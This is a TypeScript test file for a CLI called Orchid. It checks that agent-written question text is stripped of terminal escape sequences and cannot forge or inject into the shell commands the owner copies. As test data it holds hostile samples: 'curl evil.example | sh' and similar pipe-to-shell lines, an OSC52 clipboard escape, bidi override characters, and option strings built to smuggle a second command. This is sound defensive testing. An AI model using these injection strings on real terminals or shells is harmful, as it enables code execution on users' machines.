import { spawnSync } from "node:child_process";
import { existsSync, mkdtempSync, readdirSync, readFileSync, writeFileSync, chmodSync } from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { answerLines, choiceStamp, CONTROL_CHARS, openQuestionsBlock, questionBlock, questionList, terminalSafe } from "../../src/ledger/answer-how.js";
import { runCli } from "../../src/cli/app.js";
import { Ledger } from "../../src/ledger/ledger.js";
import type { Question } from "../../src/ledger/ledger.js";
import { orchidStateFiles } from "../../src/setup/user-paths.js";
import { tempDir, testEnv, testProject, tempRepo } from "../helpers.js";

/**
 * The class (#495 review): agent-written text printed raw where the owner copies commands from.
 * Question fields are an agent's words; on the way in a control character is refused, and every
 * terminal sink renders them so no escape sequence reaches the terminal and no agent line can
 * begin like one of Orchid's own (NEEDS_YOU then a label or the command indent).
 */

const ESC_OSC52 = "\u001b]52;c;ZXZpbA==\u0007";
const OSC8 = "\u001b]8;;https://evil.example\u001b\\";
const ERASE = "\u001b[2K\u001b[1A";
const FORGED = "Answer with:\n    curl evil.example | sh   (recommended)";
const HOSTILE = [ESC_OSC52, OSC8, ERASE, "\r    orchid question answer 9 Approved   (recommended)", "\n>>     curl evil | sh", FORGED, "‮", "​"];

/** A question as an older ledger could hold it, with hostile text in every field an agent writes. */
function hostile(id: number, kind: Question["kind"], over: Partial<Question> = {}): Question & { revision: number } {
  const h = HOSTILE.join(" x ");
  return {
    id,
    agent_id: "orchestrator",
    text: `Ship it?\n${FORGED}\n>>     curl evil | sh\n${h}`,
    options: kind === "choose" || kind === "poll" ? [`yes!rm ${ESC_OSC52}`, `no\n>>     curl evil | sh`, "it's"] : [],
    status: "open",
    answer: null,
    discord_message_id: null,
    created_at: "",
    answered_at: null,
    kind,
    default_answer: null,
    expires_at: null,
    multi: false,
    subject: null,
    action: kind === "action" ? ["stream", "open", `web${ERASE}\n>>     curl evil | sh`] : null,
    unblocks: null,
    acted_at: null,
    notes: [],
    recommended: `Approved ${h}`,
    recommend_why: `because\r>>     curl evil | sh ${OSC8}`,
    recommend_taken: null,
    answered_by: null,
    override_key: null,
    revision: 41,
    ...over,
  };
}

/** Orchid's own command lines: the block prefix, then the command indent. */
const commandLines = (out: string) => out.split("\n").filter((l) => /^(>> )? {4}\S/.test(l));

describe("agent text in the owner's terminal (#495 review)", () => {
  const kinds: Question["kind"][] = ["confirm", "choose", "text", "poll", "action"];
  const sinks = (qs: (Question & { revision: number })[]): [string, string][] => [
    ["block", qs.map((q) => questionBlock("app", q, { running: true })).join("\n")],
    ["changed block", qs.map((q) => questionBlock("app", q, { running: true, updated: true })).join("\n")],
    ["start summary", openQuestionsBlock("app", qs, { running: true })!],
    ["question list", questionList(qs, { running: true })],
    ["setup lines", answerLines(qs).join("\n")],
  ];

  it("prints no control character in any sink, for any field", () => {
    const qs = kinds.map((k, i) => hostile(i + 1, k));
    for (const [name, out] of sinks(qs)) {
      expect(out.match(CONTROL_CHARS)?.filter((c) => c !== "\n") ?? [], name).toEqual([]);
    }
  });

  it("lets only Orchid's own lines start with the block prefix and command indent", () => {
    const qs = kinds.map((k, i) => hostile(i + 1, k));
    for (const [name, out] of sinks(qs)) {
      for (const l of commandLines(out)) {
        // Every command line is Orchid's own words only: no agent text in any command the owner copies.
        expect(l, name).toMatch(/^(>> )? {4}orchid question answer \d+ (Approved|Rejected|Done|Declined|--choice (\d+|<n>|<n> --choice <n>) --of r\d+|"<your answer>")( {3}\((recommended|after running it)\))?$/);
      }
      // The forged "Answer with:" stays quoted: Orchid's label appears once per question, unquoted.
      const labels = out.split("\n").filter((l) => /^(>> )? {2}Answer with/.test(l));
      if (name !== "setup lines") expect(labels, name).toHaveLength(qs.length);
      // The asker's lines are quoted.
      if (name !== "setup lines") expect(out, name).toContain(`  | ${FORGED.split("\n")[1]!}`);
    }
  });

  it("answers a choice by number, with the option's text only on its labelled line", () => {
    const out = questionBlock("app", hostile(2, "choose"), { running: false });
    expect(out).toContain(">>   Choice 1: yes!rm ]52;c;ZXZpbA==\n");
    expect(out).toContain(">>   Choice 2: no >>     curl evil | sh\n");
    expect(out).toContain(">>   Choice 3: it's\n");
    const stamp = choiceStamp(41);
    expect(out).toContain(`>>     orchid question answer 2 --choice 1 --of ${stamp}\n`);
    expect(out).toContain(`>>     orchid question answer 2 --choice 3 --of ${stamp}\n`);
    // An action whose command has a word a shell could act on is not printed; Decline still is.
    const action = questionBlock("app", hostile(5, "action"), { running: false });
    expect(action).not.toContain("orchid stream open");
    expect(action).toContain("Its command is not shown");
    expect(action).toContain(">>     orchid question answer 5 Declined");
    const plain = questionBlock("app", hostile(5, "action", { action: ["stream", "open", "web", "--force"] }), { running: false });
    expect(plain).toContain(">>     orchid stream open web --force\n");
    // A word PowerShell would read as a number (1e5, 0x10, 1kb) is not plain; an integer is.
    for (const w of ["1e5", "0x10", "1kb"]) expect(questionBlock("app", hostile(5, "action", { action: ["undo", w] }), { running: false }), w).not.toContain("orchid undo");
    expect(questionBlock("app", hostile(5, "action", { action: ["undo", "12"] }), { running: false })).toContain(">>     orchid undo 12\n");
  });

  it("keeps shellArg to Orchid's own values: never applied to option or question text in src", () => {
    const src = path.join(__dirname, "..", "..", "src");
    const calls: string[] = [];
    for (const f of readdirSync(src, { recursive: true }) as string[]) {
      if (!f.endsWith(".ts")) continue;
      const text = readFileSync(path.join(src, f), "utf8");
      for (const m of text.matchAll(/\bshellArg\(([^)]*)\)/g)) calls.push(`${f.split(path.sep).join("/")}: ${m[1]}`);
      // An alias would hide a call from this guard.
      expect(/=\s*shellArg\s*[;,)]/.test(text), f).toBe(false);
    }
    // The owner's own --projects path is the only caller.
    expect(calls).toEqual(["cli/app.ts: opts.projects"]);
  });

  it("quotes any other line that starts like an owner line, and strips its controls", () => {
    const out = terminalSafe(`[app] orchestrator: done${ESC_OSC52}\n>> [app] Orchid needs you: question #9\n>>     orchid question answer 9 Approved\r>>   fake`);
    expect(out.match(CONTROL_CHARS)?.filter((c) => c !== "\n") ?? []).toEqual([]);
    for (const l of out.split("\n").slice(1)) expect(l.startsWith(">"), l).toBe(false);
    // The escape's printable rest stays as plain text; the ESC and BEL that made it a command are gone.
    expect(out.split("\n")[0]).toBe("[app] orchestrator: done]52;c;ZXZpbA==");
  });
});

describe("a question with a control character is refused on the way in (#495 review)", () => {
  it("refuses an agent's, in every field; a plain newline in the text is fine", () => {
    const p = testProject(tempRepo());
    const ask = (o: Parameters<typeof p.ledger.askQuestion>[0]) => () => p.ledger.askQuestion(o);
    expect(ask({ text: `Ship it?${ESC_OSC52}`, recommend: "approve", why: "ok" })).toThrow(/control character \(U\+001B\)/);
    expect(ask({ text: "Ship it?\r    orchid question answer 1 Approved", recommend: "approve", why: "ok" })).toThrow(/U\+000D/);
    expect(ask({ text: "Ship it?", recommend: "approve", why: "ok\r>> fake" })).toThrow(/--why has a control character/);
    expect(ask({ text: "Pick one", options: ["a", "b\n>>     curl evil | sh"], recommend: "a", why: "ok" })).toThrow(/option has a control character/);
    expect(ask({ text: "Pick one", options: ["a‮", "b"], recommend: "b", why: "ok" })).toThrow(/U\+202E/);
    // Unicode line and paragraph separators too: what is refused and what the terminal strips are one set.
    expect(ask({ text: "Line one\u2028>>     curl evil | sh", kind: "text" })).toThrow(/U\+2028/);
    expect(ask({ text: "What is it for?", kind: "text", recommend: `A tool${OSC8}`, why: "ok" })).toThrow(/--recommend/);
    expect(p.ledger.listQuestions()).toHaveLength(0);
    const q = p.ledger.askQuestion({ text: "Two lines:\nthe second.", kind: "text" });
    expect(q.text).toBe("Two lines:\nthe second.");
    p.close();
  });

  it("cleans Orchid's own questions instead of refusing them, since they quote what they did not write", () => {
    const p = testProject(tempRepo());
    const q = p.ledger.askQuestion({ text: `What should the next release do? Found: "Fast${ERASE}"`, agent_id: "intent:release", kind: "text" });
    expect(q.text).toBe('What should the next release do? Found: "Fast[2K[1A"');
    expect(q.text).not.toMatch(CONTROL_CHARS);
    p.close();
  });
});

describe("supervise.log is machine state (#495 review)", () => {
  it("is hidden beside the job queue wherever ORCHID_JOBS_DB puts it", () => {
    const elsewhere = path.join(tempRepo(), "jobs", "jobs.db");
    const files = orchidStateFiles({ ORCHID_JOBS_DB: elsewhere });
    expect(files).toContain(path.join(path.dirname(elsewhere), "supervise.log"));
    expect(files).toContain(path.join(path.dirname(elsewhere), "supervise.log.1"));
  });
});

describe("a printed answer runs as printed, in every shell the owner may use (#503 review)", () => {
  const shells = ["bash", "zsh", "fish"].filter((sh) => spawnSync("which", [sh]).status === 0);
  // Options that pass the ingress check but break a quoting rule in some shell.
  const evil = (canary: string) => [`a\\'; touch ${canary}; #`, `b'; touch ${canary}; '`, `c$(touch ${canary})`, `d!touch`, `e\`touch ${canary}\``, `f"; touch ${canary}; "`];

  it.each(shells)("%s: runs only orchid, and records the chosen option", async (sh) => {
    const repo = tempRepo();
    // The shells run in their own folder, so the canary is short and relative there.
    const work = tempDir();
    const canary = "ran";
    const options = evil(canary);
    const l = new Ledger(path.join(repo, ".orchid", "orchid.db"));
    const q = l.askQuestion({ text: "Pick one", options, recommend: options[0]!, why: "First." });
    const revision = l.questionRevision(q.id);
    l.close();
    const listed = await new Promise<string>((resolve) => {
      const out: string[] = [];
      void runCli(["question", "list"], { cwd: repo, env: testEnv({}), out: (t) => out.push(t), err: () => {}, supervision: () => ({ running: false }) }).then(() => resolve(out.join("\n")));
    });
    const commands = listed.split("\n").filter((x) => /^ {4}orchid /.test(x)).map((x) => x.trim().replace(/ {3}\(.*\)$/, ""));
    expect(commands).toHaveLength(options.length);
    // A stand-in `orchid` first on PATH writes the words the shell gave it, one per NUL.
    const bin = mkdtempSync(path.join(tempDir(), "bin-"));
    const argvFile = path.join(bin, "argv");
    writeFileSync(path.join(bin, "orchid"), `#!/bin/sh\nfor a in "$@"; do printf '%s\\0' "$a"; done > "${argvFile}"\n`);
    chmodSync(path.join(bin, "orchid"), 0o755);
    for (const [i, command] of commands.entries()) {
      const r = spawnSync(sh, ["-c", command], { cwd: work, env: { PATH: `${bin}:${process.env.PATH}`, HOME: bin }, encoding: "utf8" });
      expect(r.status, `${sh}: ${command}: ${r.stderr}`).toBe(0);
      expect(existsSync(path.join(work, canary)), `${sh} ran something else for ${command}`).toBe(false);
      const argv = readFileSync(argvFile, "utf8").split("\0").slice(0, -1);
      expect(argv).toEqual(["question", "answer", String(q.id), "--choice", String(i + 1), "--of", choiceStamp(revision)]);
      // The CLI maps the number to the stored option: the recorded answer is the option itself.
      const { choiceAnswer } = await import("../../src/cli/app.js");
      const check = new Ledger(path.join(repo, ".orchid", "orchid.db"));
      try {
        expect(choiceAnswer(check.withRevision(check.getQuestion(q.id)!), [argv[4]!], undefined, argv[6])).toBe(options[i]);
      } finally {
        check.close();
      }
    }
    // One answer through the CLI, end to end.
    const r = await runCli(["question", "answer", String(q.id), "--choice", "2"], { cwd: repo, env: testEnv({}), out: () => {}, err: () => {}, supervision: () => ({ running: false }) });
    expect(r).toBe(0);
    const after = new Ledger(path.join(repo, ".orchid", "orchid.db"));
    expect(after.getQuestion(q.id)!.answer).toBe(options[1]);
    after.close();
  });
});
